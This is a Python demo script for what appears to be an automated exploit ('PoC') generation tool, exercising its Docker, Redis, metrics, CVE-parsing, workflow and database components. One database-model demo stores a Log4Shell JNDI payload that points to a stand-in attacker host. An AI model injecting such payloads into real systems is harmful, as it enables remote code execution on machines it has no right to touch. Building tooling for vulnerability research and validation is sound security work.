#!/usr/bin/env python3
"""
AI Agentic PoC Generator - Interactive Demo (No LLM Required)
==============================================================

This script demonstrates all features that work WITHOUT LLM API keys.
"""
import asyncio
import sys
from datetime import datetime


class Colors:
    BLUE = '\033[0;34m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    CYAN = '\033[0;36m'
    MAGENTA = '\033[0;35m'
    RED = '\033[0;31m'
    BOLD = '\033[1m'
    NC = '\033[0m'


def print_header(title: str, color=Colors.CYAN):
    width = 78
    print(f"\n{color}{'═' * width}{Colors.NC}")
    print(f"{color}{Colors.BOLD}  {title}{Colors.NC}")
    print(f"{color}{'═' * width}{Colors.NC}\n")


def print_section(title: str):
    print(f"\n{Colors.BLUE}{'─' * 78}{Colors.NC}")
    print(f"{Colors.BOLD}{Colors.BLUE}  {title}{Colors.NC}")
    print(f"{Colors.BLUE}{'─' * 78}{Colors.NC}\n")


def print_success(msg: str):
    print(f"{Colors.GREEN}✅ {msg}{Colors.NC}")


def print_info(msg: str):
    print(f"{Colors.CYAN}ℹ️  {msg}{Colors.NC}")


def print_error(msg: str):
    print(f"{Colors.RED}❌ {msg}{Colors.NC}")


async def demo_docker():
    """Demo: Docker Environment Management"""
    print_section("🐳 Docker Environment Management")

    try:
        from src.environment.docker_manager import DockerManager

        dm = DockerManager()
        info = await dm.get_info()

        print_success("Docker connection successful!")
        print(f"   Version: {info.get('ServerVersion', 'Unknown')}")
        print(f"   Containers: {info.get('Containers', 0)}")
        print(f"   Images: {info.get('Images', 0)}")

        # List containers
        containers = await dm.list_containers(all=True)
        print(f"\n   Running containers: {len([c for c in containers if c['State'] == 'running'])}")
        print(f"   Total containers: {len(containers)}")

        for container in containers[:3]:  # Show first 3
            status_icon = "🟢" if container['State'] == 'running' else "🔴"
            print(f"   {status_icon} {container['Names'][0]} - {container['State']}")

    except Exception as e:
        print_error(f"Docker test failed: {e}")


async def demo_templates():
    """Demo: Exploit Templates"""
    print_section("📝 Exploit Templates")

    try:
        from src.exploit_generation.templates import TemplateManager

        tm = TemplateManager()
        templates = tm.list_templates()

        print_success(f"Found {len(templates)} exploit templates")

        for template_name in templates:
            template = tm.get_template(template_name)
            print(f"\n   🎯 {template_name.upper()}")
            print(f"      Type: {template.metadata.get('vulnerability_type', 'N/A')}")
            print(f"      Containers: {len(template.containers)}")
            print(f"      Files: {len(template.files)}")

            # Show container info
            for container in template.containers[:2]:
                print(f"      └─ {container['name']}: {container['image']}")

    except Exception as e:
        print_error(f"Template test failed: {e}")


async def demo_redis():
    """Demo: Redis Message Broker"""
    print_section("📨 Redis Message Broker (Pub/Sub)")

    try:
        from src.message_broker.redis_broker import RedisMessageBroker

        broker = RedisMessageBroker()
        await broker.connect()
        print_success("Connected to Redis")

        # Test publish
        test_msg = {
            'action': 'vulnerability_discovered',
            'cve_id': 'CVE-2021-44228',
            'severity': 'CRITICAL',
            'timestamp': datetime.now().isoformat()
        }

        await broker.publish('demo_channel', test_msg)
        print_success(f"Published message to 'demo_channel'")
        print(f"   Message: {test_msg}")

        # Test subscribe (with timeout)
        received = []

        async def handler(msg):
            received.append(msg)
            print_success(f"Received message from '{msg['channel']}'")
            print(f"   Data: {msg['data']}")

        await broker.subscribe('demo_channel', handler)
        await broker.publish('demo_channel', {'test': 'data', 'count': 42})

        # Give it time to process
        await asyncio.sleep(0.5)

        await broker.disconnect()
        print_success("Redis demo completed")

    except Exception as e:
        print_error(f"Redis test failed: {e}")


async def demo_metrics():
    """Demo: Metrics & Monitoring"""
    print_section("📊 Metrics & Monitoring")

    try:
        from src.monitoring.metrics import metrics_collector

        # Record some metrics
        metrics_collector.record_poc_generation('CVE-2021-44228', success=True, duration=5.2)
        metrics_collector.record_poc_generation('CVE-2023-1234', success=False, duration=2.1)
        metrics_collector.record_exploit_validation('CVE-2021-44228', True, 'sqli')
        metrics_collector.record_exploit_validation('CVE-2023-5678', False, 'xss')

        print_success("Recorded sample metrics")

        summary = metrics_collector.get_summary()
        print(f"\n   Metrics Summary:")
        print(f"   ├─ Total PoC generations: {summary.get('total_generations', 0)}")
        print(f"   ├─ Successful: {summary.get('successful_generations', 0)}")
        print(f"   ├─ Failed: {summary.get('failed_generations', 0)}")
        print(f"   └─ Success rate: {summary.get('success_rate', 0):.1%}")

    except Exception as e:
        print_error(f"Metrics test failed: {e}")


async def demo_parser():
    """Demo: Vulnerability Data Parser"""
    print_section("🔍 Vulnerability Data Parser")

    try:
        from src.data_ingestion.parsers.nvd_parser import NVDParser

        # Sample NVD data
        sample_nvd = {
            'cve': {
                'id': 'CVE-2021-44228',
                'sourceIdentifier': 'nvd@nist.gov',
                'published': '2021-12-10T10:15:09.000',
                'lastModified': '2023-11-07T01:15:00.000',
                'descriptions': [
                    {'lang': 'en', 'value': 'Apache Log4j2 2.0-beta9 through 2.15.0 JNDI features RCE vulnerability'}
                ],
                'metrics': {
                    'cvssMetricV31': [{
                        'cvssData': {
                            'version': '3.1',
                            'vectorString': 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
                            'baseScore': 10.0,
                            'baseSeverity': 'CRITICAL'
                        }
                    }]
                },
                'weaknesses': [{
                    'description': [{'lang': 'en', 'value': 'CWE-20'}]
                }],
                'references': [
                    {'url': 'https://logging.apache.org/log4j/2.x/security.html'}
                ]
            }
        }

        parser = NVDParser()
        parsed = parser.parse(sample_nvd)

        print_success("Parsed NVD data successfully")
        print(f"\n   CVE: {parsed['cve_id']}")
        print(f"   Severity: {parsed['severity']}")
        print(f"   CVSS Score: {parsed['cvss_score']}")
        print(f"   CVSS Version: {parsed['cvss_version']}")
        print(f"   CWE: {parsed['cwe_id']}")
        print(f"   Published: {parsed['published_date']}")
        print(f"   References: {len(parsed['references'])} URLs")

    except Exception as e:
        print_error(f"Parser test failed: {e}")


async def demo_workflow_state():
    """Demo: Workflow State Machine"""
    print_section("🔄 Workflow State Machine")

    try:
        from src.orchestration.workflow_state import WorkflowState, WorkflowStatus

        state = WorkflowState(cve_id='CVE-2021-44228')
        print_info(f"Initial state: {state.status.value}")

        # Simulate workflow transitions
        transitions = [
            (WorkflowStatus.SCRAPING, "Scraping vulnerability data..."),
            (WorkflowStatus.ANALYZING, "Analyzing vulnerability details..."),
            (WorkflowStatus.GENERATING, "Generating exploit code..."),
            (WorkflowStatus.VALIDATING, "Validating exploit..."),
            (WorkflowStatus.COMPLETED, "Workflow completed!")
        ]

        for status, description in transitions:
            state.transition_to(status)
            print_success(f"{status.value}: {description}")
            await asyncio.sleep(0.3)  # Visual effect

        print(f"\n   Workflow history:")
        for i, entry in enumerate(state.history, 1):
            print(f"   {i}. {entry['status']} at {entry['timestamp']}")

    except Exception as e:
        print_error(f"Workflow test failed: {e}")


async def demo_environment_cache():
    """Demo: Environment Caching"""
    print_section("💾 Environment Caching System")

    try:
        from src.environment.environment_cache import EnvironmentCache

        cache = EnvironmentCache()

        # Cache some environments
        environments = [
            ('sqli_mysql57', {'image': 'mysql:5.7', 'ports': [3306], 'type': 'sqli'}),
            ('xss_apache', {'image': 'httpd:2.4', 'ports': [80, 443], 'type': 'xss'}),
            ('rce_log4j', {'image': 'log4j:2.14.1', 'ports': [8080], 'type': 'rce'}),
        ]

        for env_id, config in environments:
            await cache.cache_environment(env_id, config)
            print_success(f"Cached environment: {env_id}")

        # Retrieve
        sqli_env = await cache.get_cached_environment('sqli_mysql57')
        print(f"\n   Retrieved 'sqli_mysql57':")
        print(f"   └─ {sqli_env}")

        # List all
        all_envs = await cache.list_cached_environments()
        print(f"\n   Total cached environments: {len(all_envs)}")
        for env in all_envs:
            print(f"   ├─ {env}")

    except Exception as e:
        print_error(f"Cache test failed: {e}")


async def demo_database_models():
    """Demo: Database Models"""
    print_section("💽 Database Models & Repository")

    try:
        from src.db.models import Vulnerability, ExploitTemplate, POCExecution
        from datetime import datetime

        # Create vulnerability object
        vuln = Vulnerability(
            cve_id='CVE-2021-44228',
            vulnerability_type='rce',
            severity='critical',
            cvss_score=10.0,
            cvss_version='3.1',
            description='Apache Log4j2 JNDI RCE vulnerability',
            cwe_id='CWE-20',
            source='nvd',
            published_date=datetime(2021, 12, 10),
            affected_product='log4j-core',
            affected_vendor='apache',
            affected_versions='2.0-beta9 to 2.15.0'
        )

        print_success("Created Vulnerability model:")
        print(f"   CVE: {vuln.cve_id}")
        print(f"   Type: {vuln.vulnerability_type}")
        print(f"   Severity: {vuln.severity}")
        print(f"   CVSS: {vuln.cvss_score}")

        # Create exploit template
        exploit = ExploitTemplate(
            vulnerability_type='rce',
            name='Log4Shell Exploit',
            description='JNDI injection exploit for Log4j',
            code_template='${jndi:ldap://attacker.com/a}',
            language='java',
            docker_compose='...',
            test_script='#!/bin/bash\necho "Testing..."'
        )

        print_success("\nCreated ExploitTemplate model:")
        print(f"   Name: {exploit.name}")
        print(f"   Type: {exploit.vulnerability_type}")
        print(f"   Language: {exploit.language}")

        print_info("\n💡 These models are ready to be stored in PostgreSQL")

    except Exception as e:
        print_error(f"Model test failed: {e}")


async def main():
    """Run all demos"""
    print_header("🚀 AI Agentic PoC Generator - Interactive Demo (No LLM)", Colors.MAGENTA)
    print(f"{Colors.CYAN}Testing all features that work WITHOUT LLM API keys...{Colors.NC}\n")

    demos = [
        ("Docker Management", demo_docker),
        ("Exploit Templates", demo_templates),
        ("Redis Message Broker", demo_redis),
        ("Metrics & Monitoring", demo_metrics),
        ("Data Parser", demo_parser),
        ("Workflow State", demo_workflow_state),
        ("Environment Cache", demo_environment_cache),
        ("Database Models", demo_database_models),
    ]

    results = {'passed': 0, 'failed': 0}

    for name, demo_func in demos:
        try:
            await demo_func()
            results['passed'] += 1
        except KeyboardInterrupt:
            print_error("\n\nDemo interrupted by user")
            sys.exit(0)
        except Exception as e:
            print_error(f"{name} failed: {e}")
            results['failed'] += 1

    # Summary
    print_header("📊 Demo Summary", Colors.GREEN)
    print(f"   ✅ Passed: {results['passed']}/{len(demos)}")
    print(f"   ❌ Failed: {results['failed']}/{len(demos)}")

    if results['failed'] == 0:
        print(f"\n{Colors.GREEN}{Colors.BOLD}🎉 All demos completed successfully!{Colors.NC}\n")
    else:
        print(f"\n{Colors.YELLOW}⚠️  Some demos failed. Check logs above.{Colors.NC}\n")

    print_info("💡 Next steps:")
    print(f"   1. Run scrapers: {Colors.CYAN}./test_scraper.sh --visual CVE-2021-44228{Colors.NC}")
    print(f"   2. View database: {Colors.CYAN}./show_database.sh{Colors.NC}")
    print(f"   3. Run full tests: {Colors.CYAN}poetry run python run_tests.py{Colors.NC}")
    print()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}Demo interrupted{Colors.NC}")
        sys.exit(0)
